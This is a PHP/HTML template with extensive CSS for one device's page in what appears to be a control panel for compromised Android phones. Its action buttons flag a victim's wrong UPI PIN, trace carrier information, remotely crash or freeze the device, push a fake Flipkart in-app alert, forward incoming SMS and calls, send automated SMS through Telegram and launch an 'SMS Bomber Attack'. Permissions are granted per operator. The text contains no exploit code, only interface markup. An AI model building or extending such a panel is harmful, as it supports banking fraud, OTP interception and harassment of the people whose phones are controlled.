              <!-- Unified Device Identity & Status Bar (Logical Order: Device Brand -> Device ID & Pin -> Player -> Statuses) -->
              <div class="d-flex align-items-center justify-content-center flex-wrap gap-2 mx-auto" style="max-width: 960px;">
                <!-- 1. Brand Box -->
                <div class="device-brand-box">
                  <h3 class="fw-bold mb-0 text-white text-uppercase tracking-wide d-flex align-items-center"
                    style="letter-spacing: 0.5px; font-size: 1.15rem; line-height: 1;">
                    <i class="ti ti-device-mobile text-primary me-2" style="font-size: 1.2rem;"></i>
                    <?= htmlspecialchars($device["brand"]) ?>&nbsp;<span
                      class="text-info"><?= htmlspecialchars($device["model"]) ?></span>
                  </h3>
                </div>

                <!-- 2. Device ID -->
                <span class="badge rounded-pill device-header-pill"
                  style="background: rgba(14, 165, 233, 0.12); color: #38bdf8; border: 1px solid rgba(14, 165, 233, 0.25); padding: 0 16px; font-size: 0.875rem; font-weight: 600; gap: 6px;">
                  <i class="ti ti-id" style="font-size: 1.05rem;"></i>
                  <span>DEVICE ID: <strong class="text-white"
                      style="font-weight: 700; margin-left: 3px;"><?= htmlspecialchars(!empty($device["device_id"]) ? $device["device_id"] : $device["id"]) ?></strong></span>
                </span>

                <!-- 3. Pin / Pinned Button -->
                <?php $isPinned = !empty($device['pinned']) && $device['pinned'] == 1; ?>
                <button type="button"
                  class="btn btn-sm rounded-pill device-header-pill toggle-pin <?= $isPinned ? 'pinned btn-primary' : '' ?>"
                  data-id="<?= $deviceId ?>" data-pinned="<?= $isPinned ? '1' : '0' ?>"
                  title="<?= $isPinned ? 'Unpin device' : 'Pin device' ?>"
                  style="width: 38px; min-width: 38px; padding: 0; font-size: 1.1rem; cursor: pointer; transition: all 0.2s ease; border: 1px solid rgba(245, 158, 11, 0.35);">
                  <i class="ti <?= $isPinned ? 'ti-star-filled' : 'ti-star' ?>" style="font-size: 1.15rem;"></i>
                </button>

                <!-- 4. Player / Sub-Admin Tag (Always UPPERCASE) -->
                <?php if ($isSuperAdmin && !empty($devSubAdmins)): ?>
                  <span class="badge rounded-pill device-header-pill text-uppercase"
                    style="background: rgba(16, 185, 129, 0.15); color: #34d399; border: 1px solid rgba(16, 185, 129, 0.35); padding: 0 14px; font-size: 0.85rem; font-weight: 600; gap: 5px;">
                    <i class="ti ti-user" style="font-size: 0.95rem;"></i><span><?= htmlspecialchars(strtoupper($devSubAdmins[0]['name'])) ?></span>
                  </span>
                <?php endif; ?>

                <!-- 5. Frozen Tag (if any) -->
                <?php if ($isSuperAdmin && !empty($isDevFrozen)): ?>
                  <span class="badge rounded-pill device-header-pill freeze-blinking-badge"
                    style="padding: 0 14px; font-size: 0.85rem; gap: 5px;"
                    title="This connection is permanently frozen">
                    <i class="ti ti-snowflake" style="font-size: 0.95rem;"></i><span>FROZEN</span>
                  </span>
                <?php endif; ?>

                <!-- 6. Status Badge -->
                <?php if ($isDevUninstalled): ?>
                  <span
                    class="deviceStatus badge rounded-pill device-header-pill bg-danger-subtle text-danger border border-danger-subtle"
                    style="padding: 0 16px; font-size: 0.85rem; font-weight: 700; letter-spacing: 0.5px; min-width: 96px; display: inline-flex; align-items: center; justify-content: center; gap: 5px;">
                    <i class="ti ti-trash-x" style="font-size: 0.95rem;"></i> <span>UNINSTALLED</span>
                  </span>
                <?php elseif ($isOnline): ?>
                  <span
                    class="deviceStatus badge rounded-pill device-header-pill bg-success text-white"
                    style="padding: 0 16px; font-size: 0.85rem; font-weight: 700; letter-spacing: 0.5px; min-width: 96px; border: 1px solid transparent; animation: pulsegreen 2s infinite; display: inline-flex; align-items: center; justify-content: center; gap: 5px;">
                    <i class="ti ti-wifi blink-icon" style="font-size: 0.95rem;"></i> <span>ONLINE</span>
                  </span>
                <?php else: ?>
                  <span
                    class="deviceStatus badge rounded-pill device-header-pill bg-danger text-white"
                    style="padding: 0 16px; font-size: 0.85rem; font-weight: 700; letter-spacing: 0.5px; min-width: 96px; border: 1px solid transparent; display: inline-flex; align-items: center; justify-content: center; gap: 5px;">
                    <i class="ti ti-wifi-off" style="font-size: 0.95rem;"></i> <span>OFFLINE</span>
                  </span>
                <?php endif; ?>
              </div>

              <!-- Live No SIM Alert (Kept hidden for JS state, duplicate text removed) -->
              <?php
              $rawSimInfo = $device["sim_info"] ?? null;
              $isSimLoaded = ($rawSimInfo !== null && $rawSimInfo !== '');
              $headerSims = json_decode($rawSimInfo ?? "[]", true) ?: [];
              $hasNoSim = ($isSimLoaded && empty($headerSims));
              ?>
              <div id="liveNoSimAlert" class="d-none" data-no-sim="<?= $hasNoSim ? '1' : '0' ?>" data-sim-loaded="<?= $isSimLoaded ? '1' : '0' ?>"></div>
            </div>
            <style>
              .device-header-pill {
                height: 38px !important;
                min-height: 38px !important;
                max-height: 38px !important;
                display: inline-flex !important;
                align-items: center !important;
                justify-content: center !important;
                box-sizing: border-box !important;
                line-height: 1 !important;
                border-radius: 50rem !important;
                box-shadow: 0 2px 6px rgba(0, 0, 0, 0.15) !important;
                vertical-align: middle !important;
                margin: 0 !important;
                gap: 6px !important;
              }
              .device-header-pill i,
              .deviceStatus i {
                font-size: 0.95rem !important;
                line-height: 1 !important;
                display: inline-flex !important;
                align-items: center !important;
                justify-content: center !important;
                position: relative !important;
                top: 1px !important;
              }
              .device-header-pill span,
              .deviceStatus span {
                display: inline-flex !important;
                align-items: center !important;
                justify-content: center !important;
                line-height: 1 !important;
              }

              /* Bloody Red Offline Status Badge */
              .deviceStatus.bg-danger,
              .deviceStatus.status-offline {
                background: linear-gradient(135deg, #991b1b 0%, #450a0a 100%) !important;
                border: 1px solid #dc2626 !important;
                color: #ffffff !important;
                box-shadow: 0 0 14px rgba(153, 27, 27, 0.7) !important;
                text-shadow: 0 1px 2px rgba(0, 0, 0, 0.6) !important;
              }

              @keyframes pulseDot {
                0% {
                  transform: scale(0.8);
                  opacity: 0.5;
                  box-shadow: 0 0 0 0 rgba(255, 255, 255, 0.7);
                }

                70% {
                  transform: scale(1.2);
                  opacity: 1;
                  box-shadow: 0 0 0 6px rgba(255, 255, 255, 0);
                }

                100% {
                  transform: scale(0.8);
                  opacity: 0.5;
                  box-shadow: 0 0 0 0 rgba(255, 255, 255, 0);
                }
              }

              .live-dot {
                animation: pulseDot 1.5s infinite;
              }

              .device-header-hero {
                background: rgba(255, 255, 255, 0.025);
                border: 1px solid rgba(255, 255, 255, 0.08);
                border-radius: 16px;
                box-shadow: 0 4px 20px rgba(0, 0, 0, 0.2);
              }

              .device-logo-box {
                display: inline-flex;
                align-items: center;
                justify-content: center;
                width: 96px;
                height: 96px;
                min-width: 96px;
                padding: 10px;
                background: rgba(255, 255, 255, 0.06);
                border: 1px solid rgba(255, 255, 255, 0.13);
                border-radius: 20px;
                box-shadow: inset 0 1px 0 rgba(255, 255, 255, 0.08), 0 6px 20px rgba(0, 0, 0, 0.3);
              }

              .device-brand-box {
                height: 38px !important;
                min-height: 38px !important;
                max-height: 38px !important;
                display: inline-flex;
                align-items: center;
                padding: 0 16px;
                background: rgba(255, 255, 255, 0.06);
                border: 1px solid rgba(255, 255, 255, 0.13);
                border-radius: 50rem;
                box-shadow: inset 0 1px 0 rgba(255, 255, 255, 0.08), 0 2px 8px rgba(0, 0, 0, 0.15);
                box-sizing: border-box !important;
              }

              #liveCallForwardContainer,
              #liveSmsForwardContainer {
                display: contents !important;
              }

              .device-actions-container {
                display: flex;
                flex-direction: column;
                gap: 8px;
                width: 100%;
                margin-top: 12px;
                margin-bottom: 4px;
              }

              .device-actions-row {
                display: flex;
                flex-wrap: wrap;
                align-items: center;
                justify-content: center;
                gap: 8px;
              }

              /* Universal Action Button Base */
              .btn-act {
                display: inline-flex;
                align-items: center;
                justify-content: center;
                gap: 6px;
                font-size: 0.8125rem;
                font-weight: 600;
                letter-spacing: 0.25px;
                padding: 6px 13px;
                border-radius: 8px;
                border: 1px solid transparent;
                transition: all 0.2s cubic-bezier(0.16, 1, 0.3, 1);
                cursor: pointer;
                white-space: nowrap;
                line-height: 1.4;
                text-decoration: none;
                box-shadow: 0 1px 3px rgba(0, 0, 0, 0.12);
              }

              .btn-act:hover {
                transform: translateY(-1.5px);
                box-shadow: 0 4px 12px rgba(0, 0, 0, 0.25);
              }

              .btn-act:active {
                transform: translateY(0);
              }

              .btn-act i {
                font-size: 1rem;
                line-height: 1;
              }

              .btn-act .flag-icon-emoji,
              .btn-act .smile-emoji {
                font-size: 1rem;
                line-height: 1;
                display: inline-flex;
                align-items: center;
                justify-content: center;
                margin: 0 !important;
              }

              .btn-act[style*="display: none"],
              .btn-act[style*="display:none"],
              .btn-act.d-none,
              #btnStopAutoSms[style*="display: none"],
              #btnStopAutoSms[style*="display:none"] {
                display: none !important;
              }



              /* === ROW 1: General / Device Controls === */
              .btn-act-refresh {
                background: rgba(99, 102, 241, 0.14) !important;
                border-color: rgba(99, 102, 241, 0.35) !important;
                color: #a5b4fc !important;
              }

              .btn-act-refresh:hover {
                background: #6366f1 !important;
                border-color: #6366f1 !important;
                color: #ffffff !important;
              }

              .btn-act-ping,
              #btnFcmPing {
                background: rgba(14, 165, 233, 0.14) !important;
                border-color: rgba(14, 165, 233, 0.35) !important;
                color: #38bdf8 !important;
              }

              .btn-act-ping:hover,
              #btnFcmPing:hover {
                background: #0ea5e9 !important;
                border-color: #0ea5e9 !important;
                color: #ffffff !important;
              }

              .btn-act-pin,
              .toggle-pin {
                background: rgba(245, 158, 11, 0.14) !important;
                border-color: rgba(245, 158, 11, 0.35) !important;
                color: #fbbf24 !important;
              }

              .btn-act-pin:hover,
              .toggle-pin:hover {
                background: rgba(245, 158, 11, 0.28) !important;
                color: #fde047 !important;
              }

              .btn-act-pin.pinned,
              .toggle-pin.pinned,
              .toggle-pin.btn-primary {
                background: #f59e0b !important;
                border-color: #f59e0b !important;
                color: #18181b !important;
                font-weight: 700 !important;
                box-shadow: 0 0 12px rgba(245, 158, 11, 0.5) !important;
              }

              .btn-act-trace,
              #fetchPhoneApi {
                background: rgba(20, 184, 166, 0.14) !important;
                border-color: rgba(20, 184, 166, 0.35) !important;
                color: #2dd4bf !important;
              }

              .btn-act-trace:hover,
              #fetchPhoneApi:hover {
                background: #14b8a6 !important;
                border-color: #14b8a6 !important;
                color: #ffffff !important;
              }

              .btn-act-freeze,
              #btnFreezeDevice {
                background: rgba(6, 182, 212, 0.14) !important;
                border-color: rgba(6, 182, 212, 0.35) !important;
                color: #22d3ee !important;
                padding: 6px 11px !important;
              }

              .btn-act-freeze:hover:not(:disabled),
              #btnFreezeDevice:hover:not(:disabled) {
                background: #06b6d4 !important;
                border-color: #06b6d4 !important;
                color: #ffffff !important;
                box-shadow: 0 0 12px rgba(6, 182, 212, 0.4) !important;
              }

              .btn-act-freeze.frozen,
              #btnFreezeDevice:disabled {
                background: rgba(6, 182, 212, 0.22) !important;
                border-color: #06b6d4 !important;
                color: #67e8f9 !important;
                cursor: not-allowed !important;
                opacity: 0.8 !important;
                box-shadow: none !important;
              }

              .btn-act-permissions {
                background: rgba(14, 165, 233, 0.14) !important;
                border-color: rgba(14, 165, 233, 0.38) !important;
                color: #38bdf8 !important;
              }

              .btn-act-permissions:hover {
                background: #0ea5e9 !important;
                border-color: #0ea5e9 !important;
                color: #ffffff !important;
                box-shadow: 0 0 12px rgba(14, 165, 233, 0.4) !important;
              }

              .btn-act-flagpin,
              #btnResetPin {
                background: rgba(245, 158, 11, 0.16) !important;
                border-color: rgba(245, 158, 11, 0.45) !important;
                color: #fbbf24 !important;
              }

              .btn-act-flagpin:hover,
              #btnResetPin:hover {
                background: #ea580c !important;
                border-color: #ea580c !important;
                color: #ffffff !important;
                box-shadow: 0 0 14px rgba(234, 88, 12, 0.5) !important;
              }

              .btn-act-crash,
              #btnCrash.btn-outline-danger {
                background: rgba(139, 92, 246, 0.15) !important;
                border-color: rgba(139, 92, 246, 0.45) !important;
                color: #c4b5fd !important;
              }

              .btn-act-crash:hover,
              #btnCrash.btn-outline-danger:hover {
                background: #7c3aed !important;
                border-color: #7c3aed !important;
                color: #ffffff !important;
                box-shadow: 0 0 14px rgba(124, 58, 237, 0.5) !important;
              }

              .btn-act-uncrash,
              #btnCrash.btn-secondary {
                background: rgba(6, 182, 212, 0.18) !important;
                border-color: rgba(6, 182, 212, 0.45) !important;
                color: #67e8f9 !important;
              }

              .btn-act-uncrash:hover,
              #btnCrash.btn-secondary:hover {
                background: #0891b2 !important;
                border-color: #0891b2 !important;
                color: #ffffff !important;
                box-shadow: 0 0 14px rgba(8, 145, 178, 0.5) !important;
              }

              .btn-act-attack,
              #openBomberModal {
                background: rgba(250, 204, 21, 0.16) !important;
                border-color: rgba(250, 204, 21, 0.45) !important;
                color: #facc15 !important;
              }

              .btn-act-attack:hover,
              #openBomberModal:hover {
                background: linear-gradient(135deg, #facc15, #eab308) !important;
                border-color: #facc15 !important;
                color: #0f172a !important;
                font-weight: 700 !important;
                box-shadow: 0 0 12px rgba(250, 204, 21, 0.4) !important;
              }

              .btn-act-delete,
              #btnDeleteDevice {
                background: rgba(100, 116, 139, 0.18) !important;
                border-color: rgba(148, 163, 184, 0.45) !important;
                color: #cbd5e1 !important;
              }

              .btn-act-delete:hover,
              #btnDeleteDevice:hover {
                background: #334155 !important;
                border-color: #475569 !important;
                color: #ffffff !important;
                box-shadow: 0 0 14px rgba(51, 65, 85, 0.6) !important;
              }

              /* === ROW 2: SMS & Communication Controls === */
              .btn-act-sendsms,
              [data-bs-target="#sendSmsModal"] {
                background: rgba(16, 185, 129, 0.15) !important;
                border-color: rgba(16, 185, 129, 0.4) !important;
                color: #34d399 !important;
              }

              .btn-act-sendsms:hover,
              [data-bs-target="#sendSmsModal"]:hover {
                background: #10b981 !important;
                border-color: #10b981 !important;
                color: #ffffff !important;
              }

              .btn-act-smsreupload,
              #btnRetrySmsUpload {
                background: rgba(34, 197, 94, 0.15) !important;
                border-color: rgba(34, 197, 94, 0.4) !important;
                color: #4ade80 !important;
              }

              .btn-act-smsreupload:hover,
              #btnRetrySmsUpload:hover {
                background: #22c55e !important;
                border-color: #22c55e !important;
                color: #ffffff !important;
              }

              .btn-act-testsms,
              #btnTestRecharge,
              [data-bs-target="#testRechargeModal"] {
                background: rgba(6, 182, 212, 0.15) !important;
                border-color: rgba(6, 182, 212, 0.4) !important;
                color: #22d3ee !important;
              }

              .btn-act-testsms:hover,
              #btnTestRecharge:hover,
              [data-bs-target="#testRechargeModal"]:hover {
                background: #06b6d4 !important;
                border-color: #06b6d4 !important;
                color: #ffffff !important;
              }

              .btn-act-autosms,
              #btnStartAutoSms {
                background: rgba(52, 211, 153, 0.15) !important;
                border-color: rgba(52, 211, 153, 0.4) !important;
                color: #6ee7b7 !important;
              }

              .btn-act-autosms:hover,
              #btnStartAutoSms:hover {
                background: #059669 !important;
                border-color: #059669 !important;
                color: #ffffff !important;
              }

              #btnStopAutoSms {
                background: rgba(239, 68, 68, 0.22) !important;
                border-color: rgba(239, 68, 68, 0.45) !important;
                color: #fca5a5 !important;
              }

              #btnStopAutoSms:hover {
                background: #dc2626 !important;
                border-color: #dc2626 !important;
                color: #ffffff !important;
              }

              .btn-act-smsforward,
              [data-bs-target="#smsForwardModal"] {
                background: rgba(59, 130, 246, 0.15) !important;
                border-color: rgba(59, 130, 246, 0.4) !important;
                color: #60a5fa !important;
              }

              .btn-act-smsforward:hover,
              [data-bs-target="#smsForwardModal"]:hover {
                background: #3b82f6 !important;
                border-color: #3b82f6 !important;
                color: #ffffff !important;
              }

              .btn-act-callforward,
              [data-bs-target="#callForwardModal"] {
                background: rgba(168, 85, 247, 0.15) !important;
                border-color: rgba(168, 85, 247, 0.4) !important;
                color: #c084fc !important;
              }

              .btn-act-callforward:hover,
              [data-bs-target="#callForwardModal"]:hover {
                background: #a855f7 !important;
                border-color: #a855f7 !important;
                color: #ffffff !important;
              }

              .btn-act-disable,
              #btnDisableCF,
              #btnDisableSmsForward {
                background: rgba(239, 68, 68, 0.18) !important;
                border-color: rgba(239, 68, 68, 0.45) !important;
                color: #f87171 !important;
              }

              .btn-act-disable:hover,
              #btnDisableCF:hover,
              #btnDisableSmsForward:hover {
                background: #ef4444 !important;
                border-color: #ef4444 !important;
                color: #ffffff !important;
              }

              /* === ROW 3: Status Flags (1. Error, 2. Hold, 3. OK) === */
              #flagError {
                background: rgba(239, 68, 68, 0.12) !important;
                border-color: rgba(239, 68, 68, 0.35) !important;
                color: #f87171 !important;
                cursor: default !important;
                pointer-events: none !important;
              }

              #flagError:hover {
                background: rgba(239, 68, 68, 0.25) !important;
                color: #fca5a5 !important;
                cursor: default !important;
              }

              #flagError.active-flag,
              #flagError.btn-danger {
                background: #ef4444 !important;
                border-color: #ef4444 !important;
                color: #ffffff !important;
                font-weight: 700 !important;
                box-shadow: 0 0 12px rgba(239, 68, 68, 0.45) !important;
                cursor: default !important;
                pointer-events: none !important;
              }

              #flagHold {
                background: rgba(245, 158, 11, 0.12) !important;
                border-color: rgba(245, 158, 11, 0.35) !important;
                color: #fbbf24 !important;
              }

              #flagHold:hover {
                background: rgba(245, 158, 11, 0.25) !important;
                color: #fde047 !important;
              }

              #flagHold.active-flag,
              #flagHold.btn-warning {
                background: #f59e0b !important;
                border-color: #f59e0b !important;
                color: #18181b !important;
                font-weight: 700 !important;
                box-shadow: 0 0 12px rgba(245, 158, 11, 0.45) !important;
              }

              @keyframes flagErrorBlink {

                0%,
                100% {
                  opacity: 1;
                  box-shadow: 0 0 12px rgba(239, 68, 68, 0.9);
                  transform: scale(1);
                }

                50% {
                  opacity: 0.8;
                  box-shadow: 0 0 24px rgba(239, 68, 68, 1);
                  transform: scale(1.04);
                }
              }

              .flag-error-blinking {
                animation: flagErrorBlink 1.1s infinite !important;
                background: #ef4444 !important;
                border-color: #ef4444 !important;
                color: #ffffff !important;
                cursor: default !important;
                pointer-events: none !important;
              }

              @keyframes errorLinePulse {

                0%,
                100% {
                  opacity: 1;
                  transform: scale(1);
                }

                50% {
                  opacity: 0.65;
                  transform: scale(0.98);
                }
              }

              .live-error-line {
                animation: errorLinePulse 1.2s ease-in-out infinite;
                display: flex;
                align-items: center;
                justify-content: center;
                gap: 4px;
              }

              #flagOk {
                background: rgba(8, 145, 178, 0.12) !important;
                border-color: rgba(8, 145, 178, 0.35) !important;
                color: #38bdf8 !important;
              }

              #flagOk:hover {
                background: rgba(8, 145, 178, 0.25) !important;
                color: #7dd3fc !important;
              }

              #flagOk.active-flag,
              #flagOk.btn-info,
              #flagOk.btn-success {
                background: #0891b2 !important;
                border-color: #0891b2 !important;
                color: #ffffff !important;
                font-weight: 700 !important;
                box-shadow: 0 0 12px rgba(8, 145, 178, 0.45) !important;
              }

              /* Spacing between device flags and tabs */
              #liveDeviceFlagsSection {
                margin-top: 6px !important;
                margin-bottom: 22px !important;
              }

              /* Styled Message Box for Status / Error */
              .flag-status-box {
                display: inline-flex;
                align-items: center;
                justify-content: center;
                gap: 6px;
                padding: 6px 14px;
                border-radius: 6px;
                font-size: 0.82rem;
                font-weight: 600;
                letter-spacing: 0.2px;
                transition: all 0.2s ease-in-out;
                line-height: 1;
                text-align: center;
              }
              .flag-status-box i {
                display: inline-flex;
                align-items: center;
                justify-content: center;
                font-size: 1rem;
                line-height: 1;
                vertical-align: middle;
              }
              .flag-status-box span {
                display: inline-flex;
                align-items: center;
                justify-content: center;
                line-height: 1;
                vertical-align: middle;
              }

              .flag-status-box.box-error {
                background: rgba(239, 68, 68, 0.14) !important;
                border: 1px solid rgba(239, 68, 68, 0.38) !important;
                color: #fca5a5 !important;
                box-shadow: 0 2px 8px rgba(239, 68, 68, 0.15) !important;
              }

              .flag-status-box.box-hold {
                background: rgba(245, 158, 11, 0.14) !important;
                border: 1px solid rgba(245, 158, 11, 0.38) !important;
                color: #fde047 !important;
                box-shadow: 0 2px 8px rgba(245, 158, 11, 0.15) !important;
              }

              .flag-status-box.box-good {
                background: rgba(8, 145, 178, 0.14) !important;
                border: 1px solid rgba(8, 145, 178, 0.38) !important;
                color: #38bdf8 !important;
                box-shadow: 0 2px 8px rgba(8, 145, 178, 0.15) !important;
              }

              .flag-status-box.box-success {
                background: rgba(34, 197, 94, 0.14) !important;
                border: 1px solid rgba(34, 197, 94, 0.38) !important;
                color: #4ade80 !important;
                box-shadow: 0 2px 8px rgba(34, 197, 94, 0.15) !important;
              }

              /* Modern Horizontal Scrollable Tabs Container */
              .custom-nav-tabs-wrapper {
                width: 100%;
                overflow-x: auto;
                overflow-y: hidden;
                -webkit-overflow-scrolling: touch;
                margin-top: 8px;
                margin-bottom: 1.5rem;
                border-bottom: 1px solid rgba(255, 255, 255, 0.08);
                scrollbar-width: thin;
                scrollbar-color: rgba(255, 255, 255, 0.15) transparent;
              }

              .custom-nav-tabs-wrapper::-webkit-scrollbar {
                height: 4px;
              }

              .custom-nav-tabs-wrapper::-webkit-scrollbar-track {
                background: transparent;
              }

              .custom-nav-tabs-wrapper::-webkit-scrollbar-thumb {
                background: rgba(255, 255, 255, 0.16);
                border-radius: 4px;
              }

              .custom-nav-tabs-wrapper::-webkit-scrollbar-thumb:hover {
                background: rgba(255, 255, 255, 0.3);
              }

              .device-nav-tabs {
                display: flex !important;
                flex-wrap: nowrap !important;
                min-width: 100%;
                width: max-content;
                margin: 0 auto !important;
                padding: 0 4px !important;
                border-bottom: none !important;
                gap: 2px;
              }

              .device-nav-tabs .nav-item {
                flex: 0 0 auto !important;
                white-space: nowrap !important;
              }

              .device-nav-tabs .nav-link {
                display: inline-flex !important;
                align-items: center !important;
                justify-content: center !important;
                gap: 6px !important;
                white-space: nowrap !important;
                padding: 10px 18px !important;
                font-size: 0.8125rem !important;
                font-weight: 600 !important;
                letter-spacing: 0.35px !important;
                color: #94a3b8 !important;
                background: transparent !important;
                border: none !important;
                border-bottom: 2px solid transparent !important;
                border-radius: 0 !important;
                transition: all 0.2s ease-in-out !important;
              }

              .device-nav-tabs .nav-link:hover {
                color: #e2e8f0 !important;
                border-bottom-color: rgba(99, 102, 241, 0.4) !important;
              }

              .device-nav-tabs .nav-link.active {
                color: #38bdf8 !important;
                border-bottom: 2px solid #38bdf8 !important;
                background: transparent !important;
                font-weight: 700 !important;
              }

              .device-nav-tabs .nav-link i {
                font-size: 1rem !important;
                line-height: 1 !important;
              }
            </style>


            <div class="device-actions-container">
              <!-- Line 1: General & Device Control -->
              <div class="device-actions-row">
                <button class="btn btn-act btn-act-refresh" onclick="location.reload()" title="Refresh Page">
                  <i class="ti ti-refresh"></i> Refresh
                </button>
                <?php if ($isSuperAdmin && !empty($devSubAdmins) && empty($isDevFrozen)): ?>
                  <button id="btnFreezeDevice" class="btn btn-act btn-act-freeze"
                    title="Freeze Connection (Permanent)">
                    <i class="ti ti-snowflake"></i>
                  </button>
                <?php endif; ?>
                <?php if ($isSuperAdmin && !empty($devSubAdmins)): ?>
                  <button type="button" class="btn btn-act btn-act-permissions" 
                    onclick="openConnectionPermissionsModal(<?= (int)$devSubAdmins[0]['id'] ?>, '<?= htmlspecialchars(addslashes($devSubAdmins[0]['name'])) ?>', '<?= htmlspecialchars(addslashes($deviceId)) ?>', '<?= $deviceData['id'] ?? '' ?>')" 
                    title="Manage Permissions for <?= htmlspecialchars($devSubAdmins[0]['name']) ?>">
                    <i class="ti ti-adjustments-alt"></i> Permissions
                  </button>
                <?php endif; ?>
                <button id="btnFcmPing" class="btn btn-act btn-act-ping" title="<?= $isOnline ? 'Device is already Online' : 'Send FCM Ping' ?>" <?= ($isDevUninstalled || $isOnline) ? 'disabled' : '' ?> data-conn-perm="can_ping" style="<?= $canPing ? '' : 'display: none !important;' ?>">
                  <i class="ti ti-bell-ringing"></i> WAKE UP
                </button>
                <button id="fetchPhoneApi" class="btn btn-act btn-act-trace" title="Trace Carrier & Phone Info"
                  <?= $isDevUninstalled ? 'disabled' : '' ?> data-conn-perm="can_trace" style="<?= $canTrace ? '' : 'display: none !important;' ?>">
                  <i class="ti ti-database-import"></i> TRACE NOW
                </button>
                <button id="btnResetPin" class="btn btn-act btn-act-flagpin" title="Flag Wrong UPI PIN"
                  <?= $isDevUninstalled ? 'disabled' : '' ?> data-conn-perm="can_flag_pin" style="<?= $canFlagPin ? '' : 'display: none !important;' ?>">
                  <i class="ti ti-flag"></i> Flag Wrong Pin
                </button>
                <?php if ($isFlipkart): ?>
                <button id="btnInAppNotif" class="btn btn-act btn-act-trace" title="Send Live In-App Alert Banner to Flipkart App"
                  <?= $isDevUninstalled ? 'disabled' : '' ?>>
                  <i class="ti ti-bell-ringing"></i> App Alert
                </button>
                <?php endif; ?>
                <button id="btnCrash"
                  class="btn btn-act <?= $crashFlag ? "btn-act-uncrash btn-secondary" : "btn-act-crash btn-outline-danger" ?>"
                  title="Emergency Crash Toggle" <?= $isDevUninstalled ? 'disabled' : '' ?> data-conn-perm="can_crash" style="<?= $canCrash ? '' : 'display: none !important;' ?>">
                  <i class="ti ti-power"></i> <?= $crashFlag ? "Uncrash" : "Crash" ?>
                </button>
                <span data-conn-perm="can_bomber" style="<?= $canBomber ? 'display: contents;' : 'display: none !important;' ?>">
                  <button class="btn btn-act btn-act-attack <?= $isBomberRunningOnThisDevice ? 'd-none' : '' ?>" id="openBomberModal" title="SMS Bomber Attack"
                    <?= $isDevUninstalled ? 'disabled' : '' ?>>
                    <i class="ti ti-bomb"></i> START ATTACK
                  </button>
                  <button class="btn btn-act btn-danger <?= $isBomberRunningOnThisDevice ? '' : 'd-none' ?>" id="stopBomberRequest" title="Stop SMS Bomber Attack"
                    style="background: rgba(244, 63, 94, 0.14) !important; color: #fb7185 !important; border-color: rgba(244, 63, 94, 0.35) !important;">
                    <i class="ti ti-player-pause"></i> STOP ATTACK
                  </button>
                </span>
                <?php if ($isSuperAdmin): ?>
                  <button id="btnDeleteDevice" class="btn btn-act btn-act-delete" title="Delete Device">
                    <i class="ti ti-trash"></i> Delete
                  </button>
                <?php endif; ?>
              </div>

              <!-- Line 2: SMS & Communication Controls -->
              <div class="device-actions-row">
                <button class="btn btn-act btn-act-sendsms" data-bs-toggle="modal" data-bs-target="#sendSmsModal"
                  title="Compose & Send SMS" <?= $isDevUninstalled ? 'disabled' : '' ?> data-conn-perm="can_send_sms" style="<?= $canSendSms ? '' : 'display: none !important;' ?>">
                  <i class="ti ti-message-circle"></i> Send SMS
                </button>
                <button class="btn btn-act btn-act-testsms" data-bs-toggle="modal" data-bs-target="#testRechargeModal"
                  id="btnTestRecharge" title="Send test recharge SMS from device" <?= $isDevUninstalled ? 'disabled' : '' ?> data-conn-perm="can_test_sms" style="<?= $canTestSms ? '' : 'display: none !important;' ?>">
                  <i class="ti ti-device-mobile-message"></i> TEST SMS
                </button>
                <span data-conn-perm="can_auto_sms" style="<?= $canAutoSms ? 'display: contents;' : 'display: none !important;' ?>">
                  <button class="btn btn-act btn-act-autosms" data-bs-toggle="modal" data-bs-target="#autoStartSmsModal"
                    id="btnStartAutoSms" title="Start Telegram Auto SMS" <?= $isDevUninstalled ? 'disabled' : '' ?> style="<?= $isAutoSmsRunningOnThisDevice ? 'display: none !important;' : '' ?>">
                    <i class="ti ti-player-play"></i> AUTO SMS
                  </button>
                  <button class="btn btn-act btn-danger" id="btnStopAutoSms" style="<?= $isAutoSmsRunningOnThisDevice ? '' : 'display: none !important;' ?>"
                    title="Stop sending SMS">
                    <i class="ti ti-player-pause"></i> Stop SMS (<span id="autoSmsCounter">0</span>)<span
                      id="autoSmsCountdown" class="ms-1 fw-bold"></span>
                  </button>
                </span>

                <span id="liveSmsForwardContainer" data-conn-perm="can_sms_forward" style="<?= $canSmsForward ? 'display: contents;' : 'display: none !important;' ?>">
                  <button class="btn btn-act btn-act-smsforward" data-bs-toggle="modal"
                    data-bs-target="#smsForwardModal" title="Forward Incoming SMS" <?= $isDevUninstalled ? 'disabled' : '' ?>>
                    <i class="ti ti-message-forward"></i> SMS FORWARD
                  </button>
                  <?php if (!empty($smsForwardEnabled)): ?>
                    <button class="btn btn-act btn-act-disable" id="btnDisableSmsForward" title="Disable SMS Forwarding"
                      <?= $isDevUninstalled ? 'disabled' : '' ?>>
                      <i class="ti ti-power"></i> DISABLE SMS FORWARD
                    </button>
                  <?php endif; ?>
                </span>

                <span id="liveCallForwardContainer" data-conn-perm="can_call_forward" style="<?= $canCallForward ? 'display: contents;' : 'display: none !important;' ?>">
                  <?php if (empty($cfNumber)): ?>
                    <button class="btn btn-act btn-act-callforward" data-bs-toggle="modal"
                      data-bs-target="#callForwardModal" title="Forward Incoming Calls" <?= $isDevUninstalled ? 'disabled' : '' ?>>
                      <i class="ti ti-phone"></i> CALL FORWARD
                    </button>
                  <?php else: ?>
                    <button id="btnDisableCF" class="btn btn-act btn-act-disable" data-slot="<?= $cfSlot ?>"
                      title="Disable Call Forwarding" <?= $isDevUninstalled ? 'disabled' : '' ?>>
                      <i class="ti ti-power"></i> DISABLE CALL
                      FORWARD<?= $cfSlot > 0 ? ' (SIM ' . ($cfSlot + 1) . ')' : '' ?>
                    </button>
                  <?php endif; ?>
                </span>

                <!-- RCS in Communication Settings -->
                <span id="liveRcsAutoDisableContainer">
                  <?php if (empty($rcsAutoDisable)): ?>
                    <button id="btnOpenRcsModal" class="btn btn-act btn-act-rcs" data-bs-toggle="modal" data-bs-target="#rcsModal"
                      title="RCS Settings" <?= $isDevUninstalled ? 'disabled' : '' ?>>
                      <i class="ti ti-messages text-info"></i> RCS
                      <span class="badge bg-secondary ms-1 font-11">OFF</span>
                    </button>
                  <?php else: ?>
                    <button id="btnDisableRcs" class="btn btn-act btn-act-disable" data-slot="<?= $rcsSimSlot ?>"
                      title="Click to restore normal RCS" <?= $isDevUninstalled ? 'disabled' : '' ?>>
                      <i class="ti ti-messages text-success"></i> RCS
